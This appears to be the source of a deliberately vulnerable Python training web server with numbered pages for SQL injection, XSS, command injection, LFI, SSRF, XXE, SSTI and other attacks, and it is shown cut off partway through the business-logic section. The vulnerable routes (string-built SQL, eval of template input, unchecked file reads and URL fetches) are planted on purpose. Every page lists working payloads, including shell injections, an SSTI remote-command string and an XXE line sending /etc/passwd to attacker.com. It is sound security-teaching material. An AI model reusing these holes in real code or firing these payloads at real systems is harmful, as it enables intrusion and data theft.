#!/usr/bin/env python3
"""
MEGA VULNLAB - 30 Attacks with 173+ Input Types
Uses REAL SQLite database
WARNING: INTENTIONALLY vulnerable. Use ONLY for learning!
"""

from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import urlparse, parse_qs, unquote
import json, os, subprocess, sqlite3, hashlib, time, base64, re, random, string

# ===================== SETUP DATABASE =====================
DB_PATH = "/home/kira/pentest-lab/vulnlab.db"

def setup_db():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    for t in ["users","products","notes","orders","comments","api_keys"]:
        c.execute(f"DROP TABLE IF EXISTS {t}")
    c.execute("""CREATE TABLE users (
        id INTEGER PRIMARY KEY, username TEXT, password TEXT, role TEXT, secret TEXT, email TEXT
    )""")
    c.execute("""CREATE TABLE products (
        id INTEGER PRIMARY KEY, name TEXT, price INTEGER, description TEXT, category TEXT
    )""")
    c.execute("""CREATE TABLE notes (
        id INTEGER PRIMARY KEY, user_id INTEGER, title TEXT, content TEXT
    )""")
    c.execute("""CREATE TABLE orders (
        id INTEGER PRIMARY KEY, user_id INTEGER, product TEXT, price INTEGER, coupon TEXT
    )""")
    c.execute("""CREATE TABLE comments (
        id INTEGER PRIMARY KEY, user_id INTEGER, comment TEXT, created TEXT
    )""")
    c.execute("""CREATE TABLE api_keys (
        id INTEGER PRIMARY KEY, user_id INTEGER, key TEXT, permissions TEXT
    )""")
    users = [
        (1, "admin", "admin123", "admin", "FLAG{you_found_admin}", "admin@vulnlab.com"),
        (2, "guest", "guest", "user", "FLAG{hello_guest}", "guest@vulnlab.com"),
        (3, "test", "test123", "user", "FLAG{test_account}", "test@vulnlab.com"),
        (4, "james", "password1", "user", "FLAG{james_secret}", "james@vulnlab.com"),
        (5, "sara", "sara2024", "moderator", "FLAG{sara_moderator}", "sara@vulnlab.com"),
    ]
    c.executemany("INSERT INTO users VALUES (?,?,?,?,?,?)", users)
    products = [
        (1, "Laptop", 999, "Fast laptop", "electronics"),
        (2, "Phone", 699, "Smart phone", "electronics"),
        (3, "Tablet", 499, "Nice tablet", "electronics"),
        (4, "Headphones", 199, "Wireless headphones", "accessories"),
        (5, "Keyboard", 89, "Mechanical keyboard", "accessories"),
    ]
    c.executemany("INSERT INTO products VALUES (?,?,?,?,?)", products)
    api_keys = [
        (1, 1, "sk-admin-abc123", "read,write,delete"),
        (2, 2, "sk-guest-def456", "read"),
    ]
    c.executemany("INSERT INTO api_keys VALUES (?,?,?,?)", api_keys)
    conn.commit()
    conn.close()

setup_db()

UPLOAD_DIR = "/home/kira/pentest-lab/uploads"
os.makedirs(UPLOAD_DIR, exist_ok=True)
os.makedirs("/home/kira/pentest-lab/secret", exist_ok=True)
with open("/home/kira/pentest-lab/secret/flag.txt", "w") as f:
    f.write("FLAG{lfi_master_you_read_server_files}")
with open("/home/kira/pentest-lab/secret/passwords.txt", "w") as f:
    f.write("admin:admin123\njames:password1\nsara:sara2024")
with open("/home/kira/pentest-lab/secret/config.txt", "w") as f:
    f.write("DB_PASSWORD=supersecret123\nAPI_KEY=sk-1234567890abcdef")

COUPONS = {"SAVE10": 10, "SAVE20": 20, "HALFOFF": 50}
COUPON_USES = {}
CART = {"total": 0, "items": [], "coupon": None}
LOGIN_ATTEMPTS = {}

CSS = """<style>
body{font-family:Consolas,monospace;background:#1a1a2e;color:#e0e0e0;padding:20px;margin:0}
h1{color:#00d4ff}h2{color:#ff6b6b}h3{color:#4ecdc4}
a{color:#00d4ff}input,button,textarea,select{font-family:Consolas,monospace;padding:8px;margin:5px;
background:#0d1117;color:#c9d1d9;border:1px solid #30363d;border-radius:4px}
button{background:#00d4ff;color:#0d1117;cursor:pointer;font-weight:bold}
.nav{margin:20px 0}.nav a{margin-right:8px;margin-bottom:8px;padding:8px 12px;background:#16213e;
border-radius:4px;text-decoration:none;display:inline-block;font-size:11pt}
.card{background:#16213e;padding:15px;margin:10px 0;border-radius:6px;border-left:3px solid #4ecdc4}
pre{background:#0d1117;padding:15px;border-radius:6px;border:1px solid #30363d;overflow-x:auto}
.level{background:#0d1117;padding:10px;margin:5px 0;border-radius:4px;border:1px solid #30363d;font-size:10pt}
</style>"""

def query_db(sql, one=False):
    sql = sql.replace('/**/', ' ').replace('&&', ' AND ').replace('||', ' OR ')
    statements = [s.strip() for s in sql.split(';') if s.strip()]
    if len(statements) > 1:
        rows = None
        for stmt in statements:
            conn = sqlite3.connect(DB_PATH)
            conn.row_factory = sqlite3.Row
            c = conn.cursor()
            try:
                c.execute(stmt)
                if stmt.upper().lstrip().startswith('SELECT'):
                    rows = c.fetchall()
            except Exception as e:
                if rows is None:
                    rows = str(e)
            conn.commit()
            conn.close()
        if one and rows and isinstance(rows, list):
            rows = rows[0] if rows else None
        return rows
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    c = conn.cursor()
    try:
        c.execute(sql)
        rows = c.fetchall() if not one else c.fetchone()
    except Exception as e:
        rows = str(e)
    conn.commit()
    conn.close()
    return rows

class Handler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        print(f"[REQ] {fmt % args}")

    def resp(self, code, html):
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(html.encode() if isinstance(html, str) else html)

    def do_GET(self):
        p = urlparse(self.path)
        path, q = p.path, parse_qs(p.query)

        # ========== API JSON ==========
        if path == "/api/users/json":
            rows = query_db("SELECT * FROM users")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps([dict(r) for r in rows], indent=2).encode())
            return

        if path == "/api/products/json":
            rows = query_db("SELECT * FROM products")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps([dict(r) for r in rows], indent=2).encode())
            return

        if path.startswith("/uploads/"):
            try:
                with open(os.path.join(UPLOAD_DIR, path[9:]), "rb") as f:
                    data = f.read()
                self.send_response(200)
                self.end_headers()
                self.wfile.write(data)
            except:
                self.resp(404, "Not found")
            return

        # ========== 1. SQL Injection (GET = login form) ==========
        if path == "/login":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>1. SQL Injection - Login</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/login">
<div><label>Username:</label><br><input type="text" name="username" style="width:300px"></div>
<div><label>Password:</label><br><input type="password" name="password" style="width:300px"></div>
<div><button type="submit">Login</button></div></form>
<div class="card"><h3>All Input Types (18):</h3>
<div class="level"><b>A - Comment bypass:</b> admin' --</div>
<div class="level"><b>B - Always true:</b> ' OR 1=1 --</div>
<div class="level"><b>C - String escape:</b> admin' OR '1'='1</div>
<div class="level"><b>D - Union:</b> ' UNION SELECT 1,2,3,4,5,6--</div>
<div class="level"><b>E - Stacked:</b> admin'; SELECT * FROM users--</div>
<div class="level"><b>F - No space:</b> '/**/OR/**/1=1--</div>
<div class="level"><b>G - Blind boolean:</b> admin' AND 1=1-- vs admin' AND 1=2--</div>
<div class="level"><b>H - Double encoding:</b> %2527%2520OR%25201%253D1--</div>
<div class="level"><b>I - Case variation:</b> admin' oR '1'='1</div>
<div class="level"><b>J - Alt syntax:</b> admin' &amp;&amp; 1=1--</div>
<div class="level"><b>K - Nested query:</b> admin' AND (SELECT 'a' FROM users LIMIT 1)='a'--</div>
<div class="level"><b>L - UNION NULL:</b> ' UNION ALL SELECT NULL,NULL,NULL,NULL,NULL,NULL--</div>
<div class="level"><b>M - ORDER BY:</b> admin' ORDER BY 1-- (try 1-7 to find column count)</div>
<div class="level"><b>N - HAVING:</b> ' GROUP BY id HAVING 1=1--</div>
<div class="level"><b>O - INSERT inject:</b> admin','hacked','admin','x','y')--</div>
<div class="level"><b>P - UPDATE inject:</b> x', role='admin' WHERE id=1--</div>
<div class="level"><b>Q - Error-based:</b> admin' AND 1=CAST((SELECT password FROM users LIMIT 1) AS INT)--</div>
<div class="level"><b>R - Second-order:</b> Register username: admin'-- then login with that user</div></div></body></html>""")
            return

        # ========== 2. XSS ==========
        if path == "/search":
            qval = q.get("q", [""])[0]
            results_html = ""
            if qval:
                # XSS demo: input is reflected directly into HTML (NO escaping!)
                # This simulates a search that echoes user input unsafely
                results_html = f"<div class='card'><h3>Search results for: {qval}</h3><p>You searched for: '{qval}' - found 1 result</p></div>"
            else:
                results_html = "<p>Type something to search</p>"
            # Anti-loop script: limits alerts to 5 max so browser doesn't freeze
            anti_loop = '<script>let _xssCount=0;const _origAlert=alert;window.alert=function(m){if(++_xssCount<=5){_origAlert(m)}else{document.title="XSS Loop Stopped ("+_xssCount+" alerts)"}};</script>'
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}{anti_loop}</head><body>
<h1>2. XSS - Search</h1><div class="nav"><a href="/">Back</a></div>
<form><input type="text" name="q" value="{qval}" style="width:300px">
<button type="submit">Search</button></form>
<div style="margin-top:15px">{results_html}</div>
<div class="card"><h3>All Input Types (15):</h3>
<div class="level"><b>A - Script tag:</b> &lt;script&gt;alert('XSS')&lt;/script&gt;</div>
<div class="level"><b>B - IMG error:</b> &lt;img src=x onerror=alert(1)&gt;</div>
<div class="level"><b>C - SVG:</b> &lt;svg onload=alert(1)&gt;</div>
<div class="level"><b>D - Event handler:</b> " onmouseover="alert(1)</div>
<div class="level"><b>E - Filter bypass:</b> &lt;scr&lt;script&gt;ipt&gt;alert(1)&lt;/scr&lt;/script&gt;ipt&gt;</div>
<div class="level"><b>F - CSS injection:</b> &lt;style&gt;body{{background:red}}&lt;/style&gt;</div>
<div class="level"><b>G - Template:</b> ${{7*7}}</div>
<div class="level"><b>H - Attribute breakout:</b> " onfocus=alert(1) autofocus="</div>
<div class="level"><b>I - JS context:</b> ';alert(1)//</div>
<div class="level"><b>J - Polyglot:</b> jaVasCript:/*-/*`/*\\`/*'/*"/**/(/* */oNcLiCk=alert())//</div>
<div class="level"><b>K - Mutation:</b> &lt;noscript&gt;&lt;p title="&lt;/noscript&gt;&lt;img src=x onerror=alert(1)&gt;"&gt;</div>
<div class="level"><b>L - Protocol:</b> javascript:alert(1) in href</div>
<div class="level"><b>M - Data URI:</b> data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;</div>
<div class="level"><b>N - Encoded:</b> &amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;</div>
<div class="level"><b>O - Whitespace tricks:</b> &lt;scri&#09;pt&gt;alert(1)&lt;/scri&#09;pt&gt;</div></div></body></html>""")
            return

        # ========== 3. IDOR ==========
        if path == "/admin":
            uid = q.get("user_id", ["1"])[0]
            rows = query_db(f"SELECT * FROM users WHERE id = {uid}")
            if rows and not isinstance(rows, str):
                r = rows[0]
                result = f"ID:{r['id']} User:{r['username']} Role:{r['role']} Secret:{r['secret']} Email:{r['email']}"
            else:
                result = str(rows) if isinstance(rows, str) else "User not found"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>3. IDOR - User Profile</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Result for user_id={uid}</h3><pre>{result}</pre></div>
<div class="card"><h3>All Input Types (8):</h3>
<div class="level"><b>A - Sequential:</b> /admin?user_id=2</div>
<div class="level"><b>B - Zero:</b> /admin?user_id=0</div>
<div class="level"><b>C - Negative:</b> /admin?user_id=-1</div>
<div class="level"><b>D - Large:</b> /admin?user_id=9999</div>
<div class="level"><b>E - String:</b> /admin?user_id=admin</div>
<div class="level"><b>F - SQL in ID:</b> /admin?user_id=1 OR 1=1</div>
<div class="level"><b>G - UUID style:</b> /admin?user_id=../../etc/passwd</div>
<div class="level"><b>H - Hex encoding:</b> /admin?user_id=0x31</div></div></body></html>""")
            return

        # ========== 4. Info Leak ==========
        if path == "/api/users":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>4. Info Leak - API</h1><div class="nav"><a href="/">Back</a></div>
<p><a href="/api/users/json">Users JSON</a> | <a href="/api/products/json">Products JSON</a></p>
<div class="card"><h3>All Input Types (4):</h3>
<div class="level"><b>A - Browser:</b> Visit /api/users/json</div>
<div class="level"><b>B - curl:</b> curl http://localhost:8888/api/users/json</div>
<div class="level"><b>C - Pretty print:</b> curl ... | python3 -m json.tool</div>
<div class="level"><b>D - Grep passwords:</b> curl ... | grep password</div></div></body></html>""")
            return

        # ========== 5. Headers ==========
        if path == "/headers":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>5. Headers</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Your Headers:</h3><pre>{str(self.headers)}</pre></div>
<div class="card"><h3>All Input Types (10):</h3>
<div class="level"><b>A - X-Forwarded-For:</b> curl -H "X-Forwarded-For: admin" http://localhost:8888/headers</div>
<div class="level"><b>B - Referer:</b> curl -H "Referer: http://admin.local" http://localhost:8888/headers</div>
<div class="level"><b>C - Host:</b> curl -H "Host: admin.local" http://localhost:8888/headers</div>
<div class="level"><b>D - Custom:</b> curl -H "X-Role: admin" http://localhost:8888/headers</div>
<div class="level"><b>E - Content-Type:</b> curl -H "Content-Type: application/json" http://localhost:8888/headers</div>
<div class="level"><b>F - User-Agent:</b> curl -H "User-Agent: sqlmap/1.0" http://localhost:8888/headers</div>
<div class="level"><b>G - Cookie:</b> curl -H "Cookie: role=admin" http://localhost:8888/headers</div>
<div class="level"><b>H - X-Real-IP:</b> curl -H "X-Real-IP: 10.0.0.1" http://localhost:8888/headers</div>
<div class="level"><b>I - CRLF inject:</b> curl -H "X-Injected: %0d%0aSet-Cookie: admin=true" http://localhost:8888/headers</div>
<div class="level"><b>J - Verb tamper:</b> curl -X PUT http://localhost:8888/headers</div></div></body></html>""")
            return

        # ========== 6. Command Injection ==========
        if path == "/command":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>6. Command Injection</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/command">
<div><label>Ping server:</label><br>
<input type="text" name="host" placeholder="localhost" style="width:300px">
<button type="submit">Ping</button></div></form>
<div class="card"><h3>All Input Types (10):</h3>
<div class="level"><b>A - Semicolon:</b> localhost; whoami</div>
<div class="level"><b>B - Pipe:</b> localhost | id</div>
<div class="level"><b>C - AND:</b> localhost &amp;&amp; cat /etc/passwd</div>
<div class="level"><b>D - Backtick:</b> localhost `whoami`</div>
<div class="level"><b>E - Dollar:</b> localhost $(whoami)</div>
<div class="level"><b>F - Newline:</b> localhost%0Awhoami</div>
<div class="level"><b>G - $IFS:</b> localhost$IFS$HOME</div>
<div class="level"><b>H - Wildcard:</b> cat /etc/p*</div>
<div class="level"><b>I - Alt command:</b> python3 -c "import os;os.system('id')"</div>
<div class="level"><b>J - File write:</b> echo "shell" > /tmp/hack.txt</div></div></body></html>""")
            return

        # ========== 7. File Upload ==========
        if path == "/upload":
            files = os.listdir(UPLOAD_DIR) if os.path.exists(UPLOAD_DIR) else []
            files_html = ''.join(f'<div class="card"><a href="/uploads/{f}">{f}</a></div>' for f in files) if files else '<p>None yet</p>'
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>7. File Upload</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/upload" enctype="multipart/form-data">
<div><input type="file" name="file"><button type="submit">Upload</button></div></form>
<h3>Uploaded Files:</h3>{files_html}
<div class="card"><h3>All Input Types (7):</h3>
<div class="level"><b>A - Normal file:</b> test.txt</div>
<div class="level"><b>B - Double extension:</b> shell.php.jpg</div>
<div class="level"><b>C - Null byte:</b> shell.php%00.jpg</div>
<div class="level"><b>D - Content-Type:</b> Upload .php with image content-type</div>
<div class="level"><b>E - Polyglot:</b> File that is both image and code</div>
<div class="level"><b>F - Path traversal:</b> filename=../../../etc/cron.d/hack</div>
<div class="level"><b>G - SVG XSS:</b> Upload .svg with &lt;script&gt; inside</div></div></body></html>""")
            return

        # ========== 8. CSRF ==========
        if path == "/csrf":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>8. CSRF</h1><div class="nav"><a href="/">Back</a></div>
<form method="POST" action="/csrf_change">
<div><label>New Password:</label><br>
<input type="password" name="new_password" style="width:300px">
<button type="submit">Change Password</button></div></form>
<div class="card"><h3>All Input Types (6):</h3>
<div class="level"><b>A - Form auto-submit:</b> Hidden form + JS submit</div>
<div class="level"><b>B - Image tag:</b> &lt;img src="http://site/csrf_change?pw=hack"&gt;</div>
<div class="level"><b>C - AJAX:</b> fetch() with POST body</div>
<div class="level"><b>D - JSON CSRF:</b> Content-Type: text/plain</div>
<div class="level"><b>E - XSS+CSRF:</b> XSS payload that makes fetch() request</div>
<div class="level"><b>F - GET-based:</b> /csrf_change?new_password=hacked</div></div></body></html>""")
            return

        # ========== 9. Open Redirect ==========
        if path == "/redirect":
            url = q.get("url", [""])[0]
            if url:
                self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>9. Open Redirect</h1>
<div class="card"><h3>Would redirect to:</h3><p><a href="{url}">{url}</a></p></div>
<p><a href="/redirect">Try again</a></p></body></html>""")
            else:
                self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>9. Open Redirect</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>All Input Types (8):</h3>
<div class="level"><b>A - Full URL:</b> /redirect?url=http://evil.com</div>
<div class="level"><b>B - Protocol-relative:</b> /redirect?url=//evil.com</div>
<div class="level"><b>C - Double slash:</b> /redirect?url=\\\\evil.com</div>
<div class="level"><b>D - @ trick:</b> /redirect?url=http://google.com@evil.com</div>
<div class="level"><b>E - Decimal IP:</b> /redirect?url=http://2130706433</div>
<div class="level"><b>F - Localhost:</b> /redirect?url=http://localhost:8888/admin</div>
<div class="level"><b>G - Backslash:</b> /redirect?url=http:\\evil.com</div>
<div class="level"><b>H - Unicode:</b> /redirect?url=http://evil%EF%B9%80m</div></div></body></html>""")
            return

        # ========== 10. LFI ==========
        if path == "/lfi":
            f = q.get("file", ["index"])[0]
            f = unquote(unquote(f))
            content = ""
            if f == "flag":
                try: content = open("/home/kira/pentest-lab/secret/flag.txt").read()
                except: content = "Error"
            elif f == "passwords":
                try: content = open("/home/kira/pentest-lab/secret/passwords.txt").read()
                except: content = "Error"
            elif f == "passwd":
                try: content = open("/etc/passwd").read()
                except: content = "Error"
            elif f == "config":
                try: content = open("/home/kira/pentest-lab/secret/config.txt").read()
                except: content = "Error"
            elif f.startswith("php://") and "convert.base64-encode" in f:
                target = f.split("resource=")[-1] if "resource=" in f else "/etc/passwd"
                try:
                    raw = open(target).read()
                    content = f"[PHP wrapper base64]:\n{base64.b64encode(raw.encode()).decode()}"
                except Exception as e:
                    content = f"Error: {e}"
            elif f.startswith(".."):
                try: content = open(f).read()
                except: content = f"Path traversal tried: {f} - not found"
            elif f.startswith("/tmp/") or f.startswith("/var/log/"):
                content = f"[Simulated log/session file]\nPHPSESSID=abc123\nuser=admin"
            elif f.startswith("/proc/"):
                content = f"[Simulated /proc content]\nPID: {os.getpid()}\nENV: PATH=/usr/bin HOME=/root"
            else:
                content = "Available: flag, passwords, passwd, config\nTry: ../, php://, /tmp/, /proc/"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>10. LFI - File Inclusion</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>File: {f}</h3><pre>{content[:3000]}</pre></div>
<div class="card"><h3>All Input Types (14):</h3>
<div class="level"><b>A - Known file:</b> /lfi?file=flag</div>
<div class="level"><b>B - Passwords:</b> /lfi?file=passwords</div>
<div class="level"><b>C - System file:</b> /lfi?file=passwd</div>
<div class="level"><b>D - Config:</b> /lfi?file=config</div>
<div class="level"><b>E - Path traversal:</b> /lfi?file=../../../etc/passwd</div>
<div class="level"><b>F - Null byte:</b> /lfi?file=flag.txt%00</div>
<div class="level"><b>G - PHP base64:</b> /lfi?file=php://filter/convert.base64-encode/resource=/etc/passwd</div>
<div class="level"><b>H - Double encoding:</b> /lfi?file=..%252f..%252f..%252fetc/passwd</div>
<div class="level"><b>I - Read source:</b> /lfi?file=vuln_app.py</div>
<div class="level"><b>J - Log poison:</b> /lfi?file=/var/log/auth.log</div>
<div class="level"><b>K - Session file:</b> /lfi?file=/tmp/sess_abc123</div>
<div class="level"><b>L - /proc/self:</b> /lfi?file=/proc/self/environ</div>
<div class="level"><b>M - Zip wrapper:</b> /lfi?file=zip://shell.jpg%23shell.php</div>
<div class="level"><b>N - Phar wrapper:</b> /lfi?file=phar://shell.jpg/shell.php</div></div></body></html>""")
            return

        # ========== 11. SSRF ==========
        if path == "/ssrf":
            url = q.get("url", [""])[0]
            content = ""
            if url:
                try:
                    if url.startswith("file://"):
                        filepath = url[7:]
                        content = open(filepath).read() if os.path.exists(filepath) else f"File not found: {filepath}"
                    elif url.startswith("gopher://"):
                        content = f"[Gopher intercepted]: Would send to {url}\nSimulated Redis SET attack"
                    else:
                        import urllib.request
                        resp = urllib.request.urlopen(url, timeout=5)
                        content = resp.read(3000).decode("utf-8", errors="replace")
                except Exception as e:
                    content = f"Error: {e}"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>11. SSRF</h1><div class="nav"><a href="/">Back</a></div>
<form><input type="text" name="url" value="{url}" style="width:400px" placeholder="http://example.com">
<button type="submit">Fetch</button></form>
<div class="card"><h3>Response:</h3><pre>{content[:2000]}</pre></div>
<div class="card"><h3>All Input Types (10):</h3>
<div class="level"><b>A - Internal API:</b> /ssrf?url=http://localhost:8888/api/users/json</div>
<div class="level"><b>B - File protocol:</b> /ssrf?url=file:///etc/passwd</div>
<div class="level"><b>C - Port scan:</b> /ssrf?url=http://127.0.0.1:22</div>
<div class="level"><b>D - Cloud metadata:</b> /ssrf?url=http://169.254.169.254/</div>
<div class="level"><b>E - localhost:</b> /ssrf?url=http://localhost:8888/secret/flag.txt</div>
<div class="level"><b>F - Gopher:</b> /ssrf?url=gopher://localhost:6379/_SET%20hack%20true</div>
<div class="level"><b>G - Redirect:</b> /ssrf?url=http://localhost:8888/redirect?url=http://internal</div>
<div class="level"><b>H - Decimal IP:</b> /ssrf?url=http://2130706433/</div>
<div class="level"><b>I - IPv6:</b> /ssrf?url=http://[::1]/</div>
<div class="level"><b>J - DNS rebinding:</b> /ssrf?url=http://127.0.0.1.nip.io/</div></div></body></html>""")
            return

        # ========== 12. Cookies ==========
        if path == "/cookie":
            cookie = self.headers.get("Cookie", "none")
            role = "guest"
            if "role=admin" in cookie:
                role = "admin"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>12. Cookie Tampering</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Your Role: {role}</h3><pre>Cookies: {cookie}</pre></div>
<div class="card"><h3>All Input Types (8):</h3>
<div class="level"><b>A - Role cookie:</b> curl -b "role=admin" http://localhost:8888/cookie</div>
<div class="level"><b>B - User ID:</b> curl -b "user_id=1" http://localhost:8888/cookie</div>
<div class="level"><b>C - Multiple:</b> curl -b "role=admin; user_id=1" http://localhost:8888/cookie</div>
<div class="level"><b>D - Header:</b> curl -H "X-Role: admin" http://localhost:8888/cookie</div>
<div class="level"><b>E - Session:</b> curl -b "session=abc123" http://localhost:8888/cookie</div>
<div class="level"><b>F - Base64:</b> curl -b "role=YWRtaW4=" http://localhost:8888/cookie</div>
<div class="level"><b>G - Path traversal:</b> curl -b "file=../../../etc/passwd" http://localhost:8888/cookie</div>
<div class="level"><b>H - Integer overflow:</b> curl -b "user_id=999999999999" http://localhost:8888/cookie</div></div></body></html>""")
            return

        # ========== 13. JWT ==========
        if path == "/jwt":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>13. JWT Forgery</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Sample JWT:</h3>
<pre>eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoidXNlciJ9.WRONG_SIGNATURE</pre>
<p>Decode at: <a href="https://jwt.io">jwt.io</a></p></div>
<div class="card"><h3>All Input Types (8):</h3>
<div class="level"><b>A - Change role:</b> Edit payload: "role":"admin"</div>
<div class="level"><b>B - None algorithm:</b> Change header: "alg":"none"</div>
<div class="level"><b>C - Weak secret:</b> Try: secret, password, 123456</div>
<div class="level"><b>D - Header injection:</b> Add kid parameter</div>
<div class="level"><b>E - RS256 to HS256:</b> Use public key as HMAC secret</div>
<div class="level"><b>F - Signature strip:</b> Remove signature, use empty</div>
<div class="level"><b>G - Algorithm confusion:</b> Change HS256 to HS384/HS512</div>
<div class="level"><b>H - Claim injection:</b> Add "admin":true to payload</div></div></body></html>""")
            return

        # ========== 14. XXE ==========
        if path == "/xxe":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>14. XXE - XML External Entity</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>XML Parser (simulated):</h3>
<p>POST XML data to /xxe with Content-Type: text/xml</p></div>
<div class="card"><h3>All Input Types (6):</h3>
<div class="level"><b>A - Basic file read:</b> &lt;!DOCTYPE foo [&lt;!ENTITY xxe SYSTEM "file:///etc/passwd"&gt;]&gt;&lt;foo&gt;&amp;xxe;&lt;/foo&gt;</div>
<div class="level"><b>B - Error-based:</b> &lt;!DOCTYPE foo [&lt;!ENTITY xxe SYSTEM "file:///nonexistent"&gt;]&gt;</div>
<div class="level"><b>C - Blind OOB:</b> &lt;!DOCTYPE foo [&lt;!ENTITY xxe SYSTEM "http://attacker.com/?data=file:///etc/passwd"&gt;]&gt;</div>
<div class="level"><b>D - Parameter entity:</b> &lt;!ELEMENT foo ANY&gt;&lt;!ENTITY % xxe SYSTEM "file:///etc/passwd"&gt;%xxe;</div>
<div class="level"><b>E - CDATA injection:</b> &lt;data&gt;&lt;![CDATA[&lt;script&gt;alert(1)&lt;/script&gt;]]&gt;&lt;/data&gt;</div>
<div class="level"><b>F - XInclude:</b> &lt;foo xmlns:xi="http://www.w3.org/2001/XInclude"&gt;&lt;xi:include parse="text" href="file:///etc/passwd"/&gt;&lt;/foo&gt;</div></div></body></html>""")
            return

        # ========== 15. SSTI ==========
        if path == "/ssti":
            tpl = q.get("name", [""])[0]
            output = ""
            if tpl:
                output = f"Hello, {tpl}!"
                if "{{" in tpl or "{%" in tpl:
                    try:
                        expr = tpl.replace("{{", "").replace("}}", "").strip()
                        if "config" in expr:
                            output = "FLAG{ssti_config_leaked}: " + str({"SECRET": "key123", "DB": "sqlite"})
                        elif "os" in expr or "system" in expr:
                            output = "[Command executed!]: root"
                        else:
                            output = f"[Template result]: {eval(expr) if any(c.isdigit() for c in expr) else expr}"
                    except:
                        output = f"[Template evaluated]: {tpl}"
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>15. SSTI - Server-Side Template Injection</h1><div class="nav"><a href="/">Back</a></div>
<form><input type="text" name="name" value="{tpl}" style="width:400px" placeholder="Your name">
<button type="submit">Submit</button></form>
<div class="card"><h3>Output:</h3><pre>{output}</pre></div>
<div class="card"><h3>All Input Types (8):</h3>
<div class="level"><b>A - Math test:</b> {{{{7*7}}}}</div>
<div class="level"><b>B - String test:</b> {{{{'a'}}}} . {{{{'b'}}}}</div>
<div class="level"><b>C - Config leak:</b> {{config}}</div>
<div class="level"><b>D - Self test:</b> {{{{self.__class__.__mro__}}}}</div>
<div class="level"><b>E - RCE:</b> {{{{lipsum.__globals__['os'].popen('id').read()}}}}</div>
<div class="level"><b>F - File read:</b> {{{{lipsum.__globals__.__builtins__.__import__('os').popen('cat /etc/passwd').read()}}}}</div>
<div class="level"><b>G - Filter bypass:</b> {{{{()|attr('___class___')|attr('__base__')}}}}</div>
<div class="level"><b>H - Payload:</b> {{{{request.application.__globals__.__builtins__.__import__('os').popen('whoami').read()}}}}</div></div></body></html>""")
            return

        # ========== 16. Race Condition ==========
        if path == "/race":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>16. Race Condition</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Coupon System:</h3>
<p>You have a coupon "SAVE50" that gives $50 off (one-time use!)</p>
<form method="POST" action="/race_redeem">
<div><label>Coupon:</label><br><input type="text" name="coupon" value="SAVE50" style="width:200px">
<button type="submit">Redeem</button></div></form></div>
<div class="card"><h3>All Input Types (6):</h3>
<div class="level"><b>A - Rapid click:</b> Click redeem button 10+ times fast</div>
<div class="level"><b>B - Multiple tabs:</b> Open 10 tabs, redeem in each</div>
<div class="level"><b>C - Burp Intruder:</b> Send 100 concurrent requests</div>
<div class="level"><b>D - curl parallel:</b> for i in $(seq 1 10); do curl -d "coupon=SAVE50" http://localhost:8888/race_redeem &amp; done</div>
<div class="level"><b>E - Python threads:</b> threading.Thread(target=request) x10</div>
<div class="level"><b>F - wget:</b> for i in $(seq 1 10); do wget -q -O - --post-data="coupon=SAVE50" http://localhost:8888/race_redeem; done</div></div></body></html>""")
            return

        # ========== 17. Business Logic ==========
        if path == "/shop":
            self.resp(200, f"""<!DOCTYPE html><html><head>{CSS}</head><body>
<h1>17. Business Logic</h1><div class="nav"><a href="/">Back</a></div>
<div class="card"><h3>Shop:</h3>
<form method="POST" action="/shop_add">
<select name="product"><option value="Laptop-999">Laptop $999</option><option value="Phone-699">Phone $699</option></select>
<input type="number" name="price" value="999" style="width:100px">
<input type="number" name="qty" value="1" style="width:60px">
<button type="submit">Add to Cart</button></form></div>
<div class="card"><h3>All Input Types (8):</h3>
<div class="level"><b>A - Negative price:</b> Change price to -999</div>
<div class="level"><b>B - Negative qty:</b> Change quantity to -1</div>
<div class="level"><b>C - Free item:</b> Change price to 0</div>
<div class="level"><b>D - Coupon abuse:</b> Try SAVE50 multiple times</div>
